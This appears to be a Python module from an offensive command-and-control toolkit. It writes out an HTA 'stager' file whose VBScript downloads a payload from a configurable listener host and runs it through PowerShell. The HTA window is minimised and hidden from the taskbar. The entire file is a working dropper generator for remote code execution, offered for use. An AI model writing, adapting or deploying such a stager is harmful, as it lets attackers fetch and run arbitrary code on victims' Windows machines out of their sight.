"""
HTA Generator — Generate HTA payloads
"""

import os
import base64
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class HTAConfig(StagerConfig):
    """HTA configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 80
    use_activex: bool = True
    use_wscript: bool = True


class HTAGenerator:
    """
    Generate HTA payloads
    
    Methods:
    - ActiveX XMLHTTP stager
    - WScript.Shell stager
    - PowerShell stager
    """
    
    def __init__(self, config: Optional[HTAConfig] = None):
        self.config = config or HTAConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[HTAConfig] = None) -> Tuple[str, str]:
        """
        Generate an HTA payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        return self._generate_hta()
    
    def _generate_hta(self) -> Tuple[str, str]:
        """Generate HTA payload"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        url = f"http://{lhost}:{lport}/beacon/stager"
        
        code = f'''
<html>
<head>
<title>HAVEN Stager</title>
<HTA:APPLICATION ID="Stager" APPLICATIONNAME="Stager" WINDOWSTATE="minimize" SHOWINTASKBAR="no" />
</head>
<body>
<script language="VBScript">
    Dim xhr
    Set xhr = CreateObject("Microsoft.XMLHTTP")
    xhr.Open "GET", "{url}", False
    xhr.Send
    
    Dim payload
    payload = xhr.responseBody
    
    Dim shell
    Set shell = CreateObject("WScript.Shell")
    shell.Run "powershell -e " & Base64Encode(payload), 0, True
    
    Function Base64Encode(data)
        Dim dom, node
        Set dom = CreateObject("MSXML2.DOMDocument")
        Set node = dom.createElement("b64")
        node.dataType = "bin.base64"
        node.nodeTypedValue = data
        Base64Encode = node.text
    End Function
</script>
</body>
</html>
'''
        filename = "stager.hta"
        filepath = os.path.join(self.config.output_dir, filename)
        with open(filepath, 'w') as f:
            f.write(code)
        
        return filename, code
